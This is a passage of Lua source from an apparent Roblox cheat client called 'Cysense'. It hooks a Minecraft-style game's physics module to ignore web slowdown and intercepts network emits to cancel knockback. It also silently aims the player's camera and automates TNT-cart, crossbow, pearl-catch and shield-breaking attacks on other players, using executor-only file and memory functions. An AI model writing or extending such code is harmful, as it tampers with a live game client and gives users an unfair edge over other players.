end)
if not module then return false end
local original = rawget(module, "overlaps")
if type(original) ~= "function" then return false end
if table.isfrozen and table.isfrozen(module) and setreadonly then pcall(setreadonly, module, false) end
local ok = pcall(rawset, module, "overlaps", function(pos, width, height, kind)
if AW.on and kind == "web" then return false end
return original(pos, width, height, kind)
end)
if not ok then return false end
Physics, origOverlaps = module, original
AW.hooked = true
return true
end
local function inWebCells(feet)
if typeof(feet) ~= "Vector3" then return false end
local cells = webCells()
if next(cells) == nil then return false end
for _, dy in ipairs({0.1, 0.9, 1.6}) do
local p = feet + Vector3.new(0, dy, 0)
if cells[math.floor(p.X) .. "," .. math.floor(p.Y) .. "," .. math.floor(p.Z)] then return true end
end
return false
end
-- webs used to zero the fall distance, the hook skips that, so keep the same fall protection
local function postTick()
if not AW.on then return end
local state = Controller.state
if not state or not state.pos then return end
if (state.fallDistance or 0) > 0 and (inWebCells(state.pos) or inWebCells(state.prev)) then
state.fallDistance = 0
end
end
table.insert(Controller.onTick, K.guard("Anti Web Slowdown", postTick))
local toggle
toggle = UtilitiesTab:Toggle({
Title = "Anti Web Slowdown",
Desc = "Webs no longer slow you down. You still take no fall damage when you land inside a web.",
Default = false,
Callback = function(state)
if state == true then
if not hookPhysics() then
AW.on = false
K.notifyFn("Anti Web Slowdown", "Physics module not found")
pcall(function() toggle:Set(false) end)
return
end
end
AW.on = state == true
end,
})
function K.awUnload()
AW.on = false
if AW.hooked and Physics then pcall(rawset, Physics, "overlaps", origOverlaps) end
AW.hooked = false
end
Log("INFO", "feature registered: Anti Web Slowdown")
end)
if not K.awOk then Log("ERROR", "anti web slowdown failed: " .. tostring(K.awErr)) end
UtilitiesTab:Section({ Title = "Pearl Catch" })

buildCartControls("pearl", "Auto Pearl Catch", "auto pearl catch", "Auto pearl catch",
"Looks straight up, throws an ender pearl, then a wind charge that hits it, so you land in the air. Needs an ender pearl and a wind charge in the hotbar. Works on the ground and in the air.",
UtilitiesTab, {noSection = true, lockTitle = "Lock Pearl Catch Button", buttonText = "PEARL CATCH"})

buildCartControls("horizontal", "Auto Horizontal Catch", "auto horizontal catch", "Auto horizontal catch",
"Throws the pearl up and ahead in the direction you face, then aims the wind charge at where the pearl will be. Needs an ender pearl and a wind charge in the hotbar. Works on the ground and in the air.",
UtilitiesTab, {noSection = true, lockTitle = "Lock Horizontal Catch Button", buttonText = "HORIZ CATCH"})


track(UserInputService.InputBegan:Connect(function(input, processed)
if input.UserInputType ~= Enum.UserInputType.Keyboard then return end
if K.captureId then
if UserInputService:GetFocusedTextBox() then return end
local id = K.captureId
local cart = carts[id]
local code = input.KeyCode
if code == Enum.KeyCode.Unknown then return end
if code == Enum.KeyCode.Escape then
K.captureId = nil
notify(cart.name, "Keybind cancelled")
return
end
if K.macroKeyOwner and K.macroKeyOwner(code) then
notify(cart.name, "That key is already used for the macro " .. K.macroKeyOwner(code) .. "! Press another key.")
return
end
for otherId, otherCart in pairs(carts) do
if otherId ~= id and K.keys[otherId] == code then
notify(cart.name, "That key is already used for " .. otherCart.lower .. "! Press another key.")
return
end
end
K.keys[id] = code
K.captureId = nil
K.autosaveDirty = true
K.updateKeyLabel(id)
notify(cart.name, "Keybind set to " .. code.Name)
return
end
if processed then return end
for id, cart in pairs(carts) do
if K.keys[id] and input.KeyCode == K.keys[id] then
if not cart.on then
if os.clock() - cart.lastWarn > 1.5 then
cart.lastWarn = os.clock()
notify(cart.name, "Turn on " .. cart.cap .. " first!")
end
elseif cart.start then
task.spawn(cart.start)
end
end
end
end))


SettingsTab:Section({ Title = "Cart PVP" })

SettingsTab:Slider({
Title = "Cart Step Delay",
Desc = "Ticks between rail, cart, fire and shot. 1 is fastest, raise it if a step misfires.",
Step = 1,
Value = {Min = 1, Max = 5, Default = 1},
Callback = function(val)
K.XBOW_STEP_TICKS = math.floor(val)
end,
})

SettingsTab:Slider({
Title = "Insta Cart Draw Time",
Desc = "Seconds the bow is drawn before the release (more for far carts). Lower is faster but the arrow is weaker.",
Step = 0.05,
Value = {Min = 0.1, Max = 0.5, Default = 0.2},
Callback = function(val)
K.INSTA_DRAW = val
end,
})

SettingsTab:Toggle({
Title = "Xbow Cart Fast Mode",
Desc = "Rail, fire, cart, shot back to back without waiting for the rail to confirm. Turn it off if the cart misses the rail on high ping.",
Default = true,
Callback = function(val)
K.XBOW_FAST = val
end,
})

SettingsTab:Toggle({
Title = "Anti-Knockback While Xbow Cart",
Desc = "Ignores knockback for the length of an xbow cart run. Off by default: it can desync you from the server.",
Default = false,
Callback = function(val)
Cfg.XbowAntiKB = val
if K.akSet then K.akSet(val) end
end,
})


local detectedReach = nil
if Config then
local bestRank = 0
for key, value in pairs(Config) do
if type(key) == "string" and type(value) == "number" and value >= 3 and value <= 8 then
local n = key:lower()
if n:find("reach", 1, true) then
local rank = (n:find("place", 1, true) or n:find("block", 1, true) or n:find("interact", 1, true)) and 2 or 1
if rank > bestRank then detectedReach, bestRank = value, rank end
end
end
end
end
K.CLUTCH_REACH = detectedReach and math.clamp(detectedReach, 3, 6) or 4.5

SettingsTab:Section({ Title = "Water Bucket Clutch (Experimental)" })

SettingsTab:Slider({
Title = "Water Clutch Reach",
Desc = "The water goes down the first tick the landing block is this many blocks from your eye. "
.. (detectedReach and ("Game reach found: " .. tostring(detectedReach) .. ". ") or "Game reach not found, 4.5 is the usual. ")
.. "Going higher only helps if the game accepts it.",
Step = 0.1,
Value = {Min = 3, Max = 6, Default = K.CLUTCH_REACH},
Callback = function(val)
K.CLUTCH_REACH = val
end,
})

SettingsTab:Section({ Title = "Auto Shield Break" })

SettingsTab:Toggle({
Title = "Shield Break Instant Swap",
Desc = "Swaps to the axe and swings on the same tick, then swaps back. Turn it off if swings land before the axe is in hand.",
Default = true,
Callback = function(val)
K.SHIELD_INSTANT = val and true or false
end,
})

SettingsTab:Slider({
Title = "Shield Break Reach",
Desc = "Max distance in blocks to a shielding player before the axe swing is sent.",
Step = 0.5,
Value = {Min = 2, Max = 6, Default = 3},
Callback = function(val)
K.SHIELD_REACH = val
end,
})

SettingsTab:Section({ Title = "Auto Web" })

SettingsTab:Slider({
Title = "Web Prediction",
Desc = "How far ahead of a moving player the web is placed. 1 = your ping plus about 0.27s (select tick, other players shown late, server tick). Raise it if webs land behind fast players, lower it if they land in front.",
Step = 0.1,
Value = {Min = 0.3, Max = 3, Default = 1},
Callback = function(val)
K.webPredict = val
end,
})

SettingsTab:Section({ Title = "Pearl Catch" })

SettingsTab:Slider({
Title = "Catch Delay",
Desc = "Ticks between the pearl and the wind charge. Lower is faster but you land lower: the vertical catch lands you about 19 blocks up at 3, 25 at 7, 28 at 10.",
Step = 1,
Value = {Min = 2, Max = 20, Default = 3},
Callback = function(val)
K.pearlDelay = math.floor(val)
end,
})

SettingsTab:Slider({
Title = "Horizontal Catch Angle",
Desc = "How steeply the pearl is thrown up for the horizontal catch, in degrees. The exact angle is fine-tuned within 12 degrees of this.",
Step = 1,
Value = {Min = 15, Max = 80, Default = 40},
Callback = function(val)
K.horizontalAngle = val
end,
})

local unloadCysense

SettingsTab:Section({ Title = "Client" })

SettingsTab:Button({
Title = "Unload Cysense Client",
Desc = "Removes the window, floating buttons and all hooks.",
Icon = "power",
Callback = function()
if unloadCysense then unloadCysense() end
end,
})

SettingsTab:Toggle({
Title = "Cysense Debug",
Desc = "Shows the on-screen debug log and prints log lines to the console. Warnings and errors always print.",
Default = DEBUG,
Callback = function(val)
DEBUG = val and true or false
if DEBUG then
if not (logGui and logGui.Parent) then
local guiOk, guiErr = pcall(CreateLogGui)
if not guiOk then rawWarn("[Cysense] on-screen log could not be created: " .. tostring(guiErr)) end
RefreshLogGui()
end
else
if logGui then pcall(function() logGui:Destroy() end) end
logGui, logLabel, logScroll = nil, nil, nil
env.CysenseDebugGui = nil
end
end,
})

local HS = game:GetService("HttpService")
K.FOLDER = ROOT_FOLDER
pcall(function() makefolder(K.FOLDER) end)

local configStore = nil
local AUTOSAVE_KEYS = {"ui", "pos", "potions", "keys"}

local function readConfigStore()
if configStore then return configStore end
local store = {}
if type(readfile) == "function" and IsFile(CONFIG_PATH) then
local ok, decoded = pcall(function() return HS:JSONDecode(readfile(CONFIG_PATH)) end)
if ok and type(decoded) == "table" then store = decoded end
end
configStore = store
return store
end

local function saveToFile(name, data)
local store = readConfigStore()
if name == "autosave" then
for _, key in ipairs(AUTOSAVE_KEYS) do store[key] = data[key] end
else
store[name] = data
end
pcall(function() writefile(CONFIG_PATH, HS:JSONEncode(store)) end)
end

local function loadFromFile(name)
local store = readConfigStore()
if name == "autosave" then
local data = {}
for _, key in ipairs(AUTOSAVE_KEYS) do data[key] = store[key] end
return data
end
local value = store[name]
return type(value) == "table" and value or nil
end

K.XBOW_REACH = 4.5
K.XBOW_STEP_TICKS = 1
K.XBOW_FAST = true
local xbowJob = nil



K.refillOn = true
K.refilling = false

local function isCartStack(stack)
return kindOf(stack) == "tntcart"
end

local function invClick(slot)
Net.send({a = "inv", op = "click", slot = slot, shift = false, right = false})
end

local function waitFor(cond, timeout)
local t0 = os.clock()
while os.clock() - t0 < timeout do
if cond() then return true end
task.wait(0.03)
end
return cond() and true or false
end

function K.refillCarts(slot)
if K.refilling or not K.refillOn or xbowJob or not isAlive() then return end
if not slot or hotbarAt(slot) ~= nil then return end
local invIndex = nil
for key, item in pairs(Hands.inv.inventory or {}) do
local idx = tonumber(key)
if idx and isCartStack(item) then
invIndex = idx
break
end
end
if not invIndex then return end
K.refilling = true
local invSlot = invIndex + 10
pcall(function()
Net.send({a = "inv", op = "open"})
task.wait(0.15)
invClick(invSlot)
if waitFor(function() return isCartStack(Hands.inv.cursor) end, 1) then
invClick(slot)
waitFor(function() return isCartStack(hotbarAt(slot)) end, 1)
if Hands.inv.cursor ~= nil then
invClick(invSlot)
waitFor(function() return Hands.inv.cursor == nil end, 1)
end
end
Net.send({a = "inv", op = "close"})
end)
K.refilling = false
end
local shieldJob = nil
local gapJob = nil
local clutchJob = nil
local webJob = nil
local maceJob = nil
local pearlJob = nil

local function hotbarKindSlot(kind)
return (findHotbarSlot(function(it)
return kindOf(it) == kind
end))
end

local function xbowAimPoint(base, eye, filter)
local delta = base - eye
if delta.Magnitude < 1e-4 then return base end
local hit = World.blockRay(eye, delta.Unit, 8, filter)
return hit and hit.pos or base
end

function K.findCart(near, maxDist)
if not BLOCK then return nil end
local folder = World.folder
local carts = folder and folder:FindFirstChild("Carts")
if not carts then return nil end
local best, bestD = nil, maxDist
for _, m in ipairs(carts:GetChildren()) do
if m:IsA("Model") and m:GetAttribute("CartId") then
local pos = m:GetPivot().Position / BLOCK
local d = (pos - near).Magnitude
if d <= bestD then best, bestD = pos + Vector3.new(0, 0.35, 0), d end
end
end
return best
end

function K.fireAt(cellCenter)
if not BLOCK then return false end
local folder = World.folder
local fire = folder and folder:FindFirstChild("Fire")
if not fire then return false end
for _, part in ipairs(fire:GetChildren()) do
if part:IsA("BasePart") and (part.Position / BLOCK - cellCenter).Magnitude < 0.3 then return true end
end
return false
end

function K.rayHitsBox(origin, dir, maxT, center, half)
local tmin, tmax = 0, maxT
for axisIndex = 1, 3 do
local o, d, c
if axisIndex == 1 then
o, d, c = origin.X, dir.X, center.X
elseif axisIndex == 2 then
o, d, c = origin.Y, dir.Y, center.Y
else
o, d, c = origin.Z, dir.Z, center.Z
end
local lo, hi = c - half, c + half
if math.abs(d) < 1e-9 then
if o < lo or o > hi then return false end
else
local t1, t2 = (lo - o) / d, (hi - o) / d
if t1 > t2 then t1, t2 = t2, t1 end
tmin = math.max(tmin, t1)
tmax = math.min(tmax, t2)
if tmin > tmax then return false end
end
end
return true
end

function K.cartAimPoint(eye, center, ignoreFire)
local cells = {}
local fire = World.folder and World.folder:FindFirstChild("Fire")
if fire and BLOCK and not ignoreFire then
for _, part in ipairs(fire:GetChildren()) do
if part:IsA("BasePart") then table.insert(cells, part.Position / BLOCK) end
end
end
-- [PERF] offsets live in one shared table and candidate points are built only when they are reached
local offsets = K.CART_AIM_OFFSETS
if not offsets then
offsets = {
{0, 0.3, 0}, {0.3, 0, 0}, {-0.3, 0, 0}, {0, 0, 0.3}, {0, 0, -0.3},
{0.3, 0.3, 0}, {-0.3, 0.3, 0}, {0, 0.3, 0.3}, {0, 0.3, -0.3},
{0.4, 0.2, 0.4}, {-0.4, 0.2, 0.4}, {0.4, 0.2, -0.4}, {-0.4, 0.2, -0.4},
{0, -0.25, 0}, {0.4, 0, 0}, {-0.4, 0, 0}, {0, 0, 0.4}, {0, 0, -0.4},
}
K.CART_AIM_OFFSETS = offsets
end
for candidateIndex = 0, #offsets do
local point = center
if candidateIndex > 0 then
local off = offsets[candidateIndex]
point = center + Vector3.new(off[1], off[2], off[3])
end
local delta = point - eye
local dist = delta.Magnitude
if dist > 1e-4 then
local dir = delta.Unit
local clear = true
for _, cell in ipairs(cells) do
if K.rayHitsBox(eye, dir, dist, cell, 0.5) then clear = false break end
end
if clear then
local wall = World.blockRay(eye, dir, dist, {"Solid"})
if not wall or wall.dist >= dist - 0.05 then return point end
end
end
end
return center
end

K.INSTA_DRAW = 0.2

local function finishXbow(job)
Input.setVirtual("use", false)
if Hands.using and (Hands.using.kind == "crossbow" or Hands.using.kind == "bow") then pcall(Hands.stopUsing, false) end
if u116_queue and Hands.inv.selected ~= job.prevSlot then u116_queue.select = job.prevSlot end
xbowJob = nil
if job.cartUsed and K.refillOn then task.delay(0.4, K.refillCarts, job.cartSlot) end
end

local function onXbowTick(state)
local job = xbowJob
if not job then return end
if not state or not isAlive() or not u116_queue then
finishXbow(job)
return
end
local tick = Controller.tickCount
local step = job.steps[job.idx]
local eye = Controller.eye()
local function aimAt(point)
local delta = point - eye
if delta.Magnitude > 1e-4 then
local unit = delta.Unit
silentLook(math.atan2(-unit.X, -unit.Z), math.asin(math.clamp(unit.Y, -0.999, 0.999)))
end
end
local function aimStep(pending)
if not eye then return end
if job.holdAim and tick <= job.holdAim.untilTick then
aimAt(job.holdAim.point)
elseif pending and pending.kind == "use" then
if pending.rail then
aimAt(xbowAimPoint(job.floor, eye, {"Solid"}))
elseif pending.fire then
aimAt(xbowAimPoint(job.fireFloor, eye, {"Solid"}))
elseif pending.cart then
aimAt(xbowAimPoint(job.floor, eye, {"Solid", "Rails"}))
else
-- [XBOW] the shot goes at the part of the cart whose line from your eye runs through the middle of the fire cell
local cart = K.findCart(job.railCenter or job.floor, 1.2)
local cartPos = cart or ((job.railCenter or job.floor) + Vector3.new(0, 0.35, 0))
local shot = job.fireCell and K.xbowShotPoint(eye, cartPos, job.fireCell) or nil
aimAt(shot or (cart and K.cartAimPoint(eye, cart, true)) or cartPos)
end
end
end
aimStep(step)
if tick < job.nextTick then return end
if not step then
finishXbow(job)
return
end
if step.kind == "use" and step.cart and not job.fast then
local ready = false
if eye then
local delta = job.floor - eye
if delta.Magnitude > 1e-4 then
local rh = World.blockRay(eye, delta.Unit, 8, {"Solid", "Rails"})
ready = rh ~= nil and rh.part ~= nil and rh.part:GetAttribute("Block") == "Rail"
end
end
if not ready then
-- [XBOW] the rail is still being confirmed: the flint n steel goes down meanwhile instead of idling a tick
local following = job.steps[job.idx + 1]
if following and following.kind == "use" and following.fire and not job.fireFirst then
job.fireFirst = true
job.steps[job.idx], job.steps[job.idx + 1] = following, step
step = following
aimStep(step)
else
job.waited = (job.waited or 0) + 1
if job.waited > 30 then
notify("Xbow Cart", "The rail did not place")
finishXbow(job)
end
return
end
end
end
if step.kind == "use" then
if Hands.using then pcall(Hands.stopUsing, false) end
if Hands.inv.selected ~= step.slot then u116_queue.select = step.slot end
u116_queue.uses = (u116_queue.uses or 0) + 1
if step.cart then
job.cartUsed = true
job.cartSlot = step.slot
end
job.idx = job.idx + 1
job.waited = 0
job.nextTick = tick + K.XBOW_STEP_TICKS
elseif step.kind == "draw" then
if not job.drawStart then
if Hands.using then pcall(Hands.stopUsing, false) end
if Hands.inv.selected ~= step.slot then u116_queue.select = step.slot end
job.drawStart = os.clock()
job.nextTick = tick + 1
return
end
Input.setVirtual("use", true)
local cart = K.findCart(job.floor, 2.5)
local held = os.clock() - job.drawStart
local reach = eye and ((cart or (job.floor + Vector3.new(0, 0.35, 0))) - eye).Magnitude or 0
local needed = K.INSTA_DRAW + math.clamp((reach - 3) / 7, 0, 1) * 0.8
if held >= needed and (cart or held > 1.5) and eye then
local point = cart and K.cartAimPoint(eye, cart) or (job.floor + Vector3.new(0, 0.35, 0))
aimAt(point)
job.holdAim = {point = point, untilTick = tick + 1}
Input.setVirtual("use", false)
job.drawStart = nil
job.idx = job.idx + 1
job.nextTick = tick + 2
end
else
local held = hotbarAt(step.slot)
if held and held.loaded then
Input.setVirtual("use", false)
job.charging = nil
job.idx = job.idx + 1
-- [XBOW] the rail goes down on this same tick instead of one tick later (a raised Cart Step Delay still applies)
job.nextTick = tick + math.max(0, K.XBOW_STEP_TICKS - 1)
if job.nextTick <= tick then return onXbowTick(state) end
elseif not job.charging then
-- [XBOW] a draw you already started is kept, and with the crossbow in hand the draw starts right now
local drawing = Hands.using and Hands.using.kind == "crossbow" and Hands.inv.selected == step.slot
if Hands.using and not drawing then pcall(Hands.stopUsing, false) end
if Hands.inv.selected ~= step.slot then
u116_queue.select = step.slot
else
Input.setVirtual("use", true)
end
job.charging = tick
job.nextTick = tick + 1
elseif tick - job.charging > 45 then
Input.setVirtual("use", false)
job.charging = nil
job.idx = job.idx + 1
job.nextTick = tick + K.XBOW_STEP_TICKS
else
Input.setVirtual("use", true)
end
end
end

table.insert(Controller.beforeTick, 1, K.guard("Xbow Cart", onXbowTick))
Log("INFO", "feature registered: Xbow Cart")


function K.akActive()
return Cfg.XbowAntiKB and xbowJob ~= nil
end


function K.akSet(enabled)
if enabled and not K.akRestore then
local originalEmit = Net.emit
if type(originalEmit) ~= "function" then
warn("[Cysense] anti-knockback: Net.emit not found, feature disabled")
return
end
Net.emit = function(name, data)
if (name == "kb" or name == "kbSet") and K.akActive() then return end
return originalEmit(name, data)
end
K.akRestore = function()
Net.emit = originalEmit
K.akRestore = nil
end
elseif not enabled and K.akRestore then
pcall(K.akRestore)
end
end

-- [XBOW] Length of the segment a->b that lies inside a box (centre c, half sizes hx, hy, hz).
function K.xbowChord(a, b, c, hx, hy, hz)
local t0, t1 = 0, 1
local o = {a.X, a.Y, a.Z}
local d = {b.X - a.X, b.Y - a.Y, b.Z - a.Z}
local m = {c.X, c.Y, c.Z}
local h = {hx, hy, hz}
for i = 1, 3 do
if math.abs(d[i]) < 1e-9 then
if o[i] < m[i] - h[i] or o[i] > m[i] + h[i] then return 0 end
else
local ta, tb = (m[i] - h[i] - o[i]) / d[i], (m[i] + h[i] - o[i]) / d[i]
if ta > tb then ta, tb = tb, ta end
t0, t1 = math.max(t0, ta), math.min(t1, tb)
if t0 >= t1 then return 0 end
end
end
return (t1 - t0) * math.sqrt(d[1] * d[1] + d[2] * d[2] + d[3] * d[3])
end

-- [XBOW] Picks where the flint n steel goes, and where the arrow has to go so it flies through that fire.
-- Every one of the 8 cells around the rail is scored by the best shot it allows: for each spot on the cart the chord
-- of your shot line (eye to that spot) inside the fire cell is measured, averaged over a few positions around you so a
-- step or strafe during the run does not move the line off it. Straight sides and corners are treated the same, so
-- when you stand diagonal the corner on your line is used, and close up the cell on your line that you are not
-- standing in wins. A cell only counts when you can see and reach the top of its floor block and the shot is not
-- blocked by a wall. Returns the floor point to aim the fire at and the floor cell, or nil.
K.XBOW_FIRE_MIN_CHORD = 0.12

function K.xbowShotOffsets()
local offsets = K.XBOW_SHOT_OFFSETS
if not offsets then
offsets = {}
for _, y in ipairs({0.05, -0.1, 0.2}) do
for _, x in ipairs({0, -0.25, 0.25}) do
for _, z in ipairs({0, -0.25, 0.25}) do
table.insert(offsets, Vector3.new(x, y, z))
end
end
end
K.XBOW_SHOT_OFFSETS = offsets
end
return offsets
end

-- every spot on the cart ranked by how much of the shot line runs through the fire cell (fireCell = the floor cell)
function K.xbowShotRank(eyes, cartPos, fireCell)
local centre = Vector3.new(fireCell.X + 0.5, fireCell.Y + 1.5, fireCell.Z + 0.5)
local ranked = {}
for _, off in ipairs(K.xbowShotOffsets()) do
local point = cartPos + off
local total = 0
for _, e in ipairs(eyes) do
total = total + K.xbowChord(e, point, centre, 0.35, 0.5, 0.35)
end
-- a small pull to the middle of the cart so a tie never sends the arrow at an edge
local score = total / #eyes - 0.1 * math.sqrt(off.X * off.X + off.Z * off.Z)
table.insert(ranked, {point = point, score = score})
end
table.sort(ranked, function(x, y) return x.score > y.score end)
return ranked
end

-- first spot of the ranking that the arrow can reach without a wall in the way
function K.xbowClearShot(eye, ranked)
for _, entry in ipairs(ranked) do
local delta = entry.point - eye
local dist = delta.Magnitude
if dist > 1e-4 then
local wall = World.blockRay(eye, delta.Unit, dist, {"Solid"})
if not wall or wall.dist >= dist - 0.05 then return entry.point, entry.score end
end
end
return nil
end

-- where the arrow is aimed on the shot tick, from your eye as it is right then
function K.xbowShotPoint(eye, cartPos, fireCell)
local point, score = K.xbowClearShot(eye, K.xbowShotRank({eye}, cartPos, fireCell))
if point and score >= 0.02 then return point end
return nil
end

function K.xbowPickFire(hit, state, eye)
if not (hit and hit.cell and state and state.pos and eye) then return nil end
local base = hit.cell
local cart = Vector3.new(base.X + 0.5, base.Y + 1.35, base.Z + 0.5)
local flat = Vector3.new(eye.X - cart.X, 0, eye.Z - cart.Z)
local bearing = flat.Magnitude > 1e-4 and flat.Unit or Vector3.new(1, 0, 0)
local side = Vector3.new(-bearing.Z, 0, bearing.X)
local eyes = {
eye,
eye + side * 0.3, eye - side * 0.3,
eye + bearing * 0.3, eye - bearing * 0.3,
}
local options = {}
for dx = -1, 1 do
for dz = -1, 1 do
if dx ~= 0 or dz ~= 0 then
local cell = base + Vector3.new(dx, 0, dz)
local centre = Vector3.new(cell.X + 0.5, cell.Y + 1.5, cell.Z + 0.5)
local dir = Vector3.new(dx, 0, dz).Unit
-- fire inside your own body burns you: skip every cell your box touches
local inside = math.abs(state.pos.X - centre.X) < 0.85 and math.abs(state.pos.Z - centre.Z) < 0.85
local ranked = K.xbowShotRank(eyes, cart, cell)
table.insert(options, {
cell = cell,
ranked = ranked,
inside = inside,
score = ranked[1].score + 0.01 * dir:Dot(bearing),
})
end
end
end
table.sort(options, function(x, y) return x.score > y.score end)
local samples = {
{0, 0}, {0.3, 0}, {-0.3, 0}, {0, 0.3}, {0, -0.3}, {0.3, 0.3}, {-0.3, 0.3}, {0.3, -0.3}, {-0.3, -0.3},
}
local function placePoint(cell)
for _, off in ipairs(samples) do
local point = cell + Vector3.new(0.5 + off[1], 1, 0.5 + off[2])
local delta = point - eye
local dist = delta.Magnitude
if dist > 1e-4 and dist <= K.XBOW_REACH - 0.1 then
local ray = World.blockRay(eye, delta.Unit, dist + 0.5, {"Solid"})
if ray and ray.cell == cell and ray.normal.Y > 0.5 and ray.pos then
return ray.pos
end
end
end
return nil
end
local fallback = nil
for pass = 1, 2 do
for _, option in ipairs(options) do
if not option.inside then
fallback = fallback or option
if (pass == 2 or option.score >= K.XBOW_FIRE_MIN_CHORD) and K.xbowClearShot(eye, option.ranked) then
local point = placePoint(option.cell)
if point then return point, option.cell end
end
end
end
end
if fallback then return fallback.cell + Vector3.new(0.5, 1, 0.5), fallback.cell end
return nil
end
local function startXbowCart()
if xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() or not isAlive() then return end
if not queueReady("Xbow Cart") then return end
if K.refilling then
notify("Xbow Cart", "Refilling carts, try again in a second!")
return
end
local state = Controller.state
local eye = Controller.eye()
if not state or not eye then return end
local railSlot = hotbarKindSlot("rail")
local cartSlot = hotbarKindSlot("tntcart")
local fireSlot = hotbarKindSlot("igniter")
local bowSlot = hotbarKindSlot("crossbow")
local missing = {}
if not railSlot then table.insert(missing, "rail") end
if not cartSlot then table.insert(missing, "TNT minecart") end
if not fireSlot then table.insert(missing, "flint n steel") end
if not bowSlot then table.insert(missing, "crossbow") end
if #missing > 0 then
notify("Xbow Cart", "Put " .. table.concat(missing, ", ") .. " in your hotbar!")
return
end
if Hands.hasItem and not Hands.hasItem("arrow") then
notify("Xbow Cart", "You need arrows!")
return
end
local hit = World.blockRay(eye, Controller.look(), K.XBOW_REACH, {"Solid"})
if not hit or hit.normal.Y < 0.5 then
notify("Xbow Cart", "Look at the floor within 4 blocks")
return
end
local steps = {}
local bow = hotbarAt(bowSlot)
if not (bow and bow.loaded) then table.insert(steps, {kind = "charge", slot = bowSlot}) end
table.insert(steps, {kind = "use", slot = railSlot, rail = true})
if K.XBOW_FAST then
-- [XBOW] fast: rail, fire, cart, shot with no idle tick; the server handles them in the order they are sent
table.insert(steps, {kind = "use", slot = fireSlot, fire = true})
table.insert(steps, {kind = "use", slot = cartSlot, cart = true})
else
table.insert(steps, {kind = "use", slot = cartSlot, cart = true})
table.insert(steps, {kind = "use", slot = fireSlot, fire = true})
end
table.insert(steps, {kind = "use", slot = bowSlot})
local fireAim, fireCell = K.xbowPickFire(hit, state, eye)
local fireFloor = fireAim
if not fireFloor then
local toPlayer = Vector3.new(state.pos.X - (hit.cell.X + 0.5), 0, state.pos.Z - (hit.cell.Z + 0.5))
local side
if math.abs(toPlayer.X) >= math.abs(toPlayer.Z) then
side = Vector3.new(toPlayer.X >= 0 and 1 or -1, 0, 0)
else
side = Vector3.new(0, 0, toPlayer.Z >= 0 and 1 or -1)
end
fireCell = hit.cell + side
fireFloor = fireCell + Vector3.new(0.5, 1, 0.5)
end
xbowJob = {
steps = steps,
idx = 1,
nextTick = Controller.tickCount,
prevSlot = Hands.inv.selected,
floor = hit.pos,
railCenter = hit.cell + Vector3.new(0.5, 1, 0.5),
fireFloor = fireFloor,
fireCell = fireCell,
fast = K.XBOW_FAST,
}
end

local function startInstaCart()
if xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() or not isAlive() then return end
if not queueReady("Insta Cart") then return end
if K.refilling then
notify("Insta Cart", "Refilling carts, try again in a second!")
return
end
local state = Controller.state
local eye = Controller.eye()
if not state or not eye then return end
local railSlot = hotbarKindSlot("rail")
local cartSlot = hotbarKindSlot("tntcart")
local bowSlot = hotbarKindSlot("bow")
local missing = {}
if not railSlot then table.insert(missing, "rail") end
if not cartSlot then table.insert(missing, "TNT minecart") end
if not bowSlot then table.insert(missing, "bow") end
if #missing > 0 then
notify("Insta Cart", "Put " .. table.concat(missing, ", ") .. " in your hotbar!")
return
end
if Hands.hasItem and not Hands.hasItem("arrow") then
notify("Insta Cart", "You need arrows!")
return
end
local hit = World.blockRay(eye, Controller.look(), K.XBOW_REACH, {"Solid"})
if not hit or hit.normal.Y < 0.5 then
notify("Insta Cart", "Look at the floor within 4 blocks")
return
end
xbowJob = {
steps = {
{kind = "use", slot = railSlot, rail = true},
{kind = "use", slot = cartSlot, cart = true},
{kind = "draw", slot = bowSlot},
},
idx = 1,
nextTick = Controller.tickCount,
prevSlot = Hands.inv.selected,
floor = hit.pos,
insta = true,
}
end


K.shieldOn = false
K.shieldPriority = "Closest to crosshair"
K.SHIELD_REACH = 3
K.SHIELD_INSTANT = true
K.SHIELD_COOLDOWN = 0
K.SHIELD_RETRY = 0.2
K.shieldLastWarn = 0
K.shieldCooldownUntil = 0
K.shieldTried = {}

local function isAxeStack(stack)
if type(stack) ~= "table" then return false end
if kindOf(stack) == "axe" then return true end
local id = stack.id
return type(id) == "string" and id:match("axe$") ~= nil and id:match("pickaxe$") == nil
end


function K.isShielding(char)
local using = char:GetAttribute("Using")
return type(using) == "string" and using:lower():find("shield", 1, true) ~= nil
end

local function charPos(char)
local hrp = char and char:FindFirstChild("HumanoidRootPart")
if not (hrp and BLOCK) then return nil end
return hrp.Position / BLOCK
end


function K.hasLineOfSight(eye, char, chestPos)
local points = {chestPos}
local head = char and char:FindFirstChild("Head")
if head and BLOCK then table.insert(points, head.Position / BLOCK) end
for _, point in ipairs(points) do
local delta = point - eye
local dist = delta.Magnitude
if dist > 1e-3 then
local wall = World.blockRay(eye, delta.Unit, dist, {"Solid"})
if wall and wall.dist < dist - 0.3 then return false end
end
end
return true
end

function K.pickShieldTarget(eye)
local look = Controller.look()
local best, bestScore = nil, math.huge
for _, plr in ipairs(Players:GetPlayers()) do
local char = plr ~= LP and not K.isOwnerPlayer(plr) and plr.Character
local tried = K.shieldTried[plr]
if char and not (tried and os.clock() - tried < K.SHIELD_RETRY) then
local hum = char:FindFirstChildOfClass("Humanoid")
local pos = charPos(char)
local mode = char:GetAttribute("Gamemode")
if hum and hum.Health > 0 and char:GetAttribute("Alive") ~= false and mode ~= "spectator" and pos and K.isShielding(char) then
local delta = pos - eye
local dist = delta.Magnitude
if dist > 1e-3 and dist <= K.SHIELD_REACH then
if K.hasLineOfSight(eye, char, pos) then
local score
if K.shieldPriority == "Nearest person" then
score = dist
else
score = math.acos(math.clamp(look:Dot(delta.Unit), -1, 1))
end
if score < bestScore then best, bestScore = plr, score end
end
end
end
end
end
return best
end

local function finishShield(job)
if u116_queue and job.prevSlot and Hands.inv.selected ~= job.prevSlot then u116_queue.select = job.prevSlot end
shieldJob = nil
K.shieldCooldownUntil = os.clock() + K.SHIELD_COOLDOWN
end

local function shieldLook(eye, pos)
local delta = pos - eye
if delta.Magnitude > 1e-4 then
local unit = delta.Unit
silentLook(math.atan2(-unit.X, -unit.Z), math.asin(math.clamp(unit.Y, -0.999, 0.999)))
end
end



local function onShieldTick(state)
local job = shieldJob
local tick = Controller.tickCount
if job then
if not state or not isAlive() or not u116_queue then
finishShield(job)
return
end
local eye = Controller.eye()
local char = job.target and job.target.Character
local pos = char and charPos(char)
if not eye or not pos then
finishShield(job)
return
end
if not job.attacked then
if tick < job.attackAt then return end
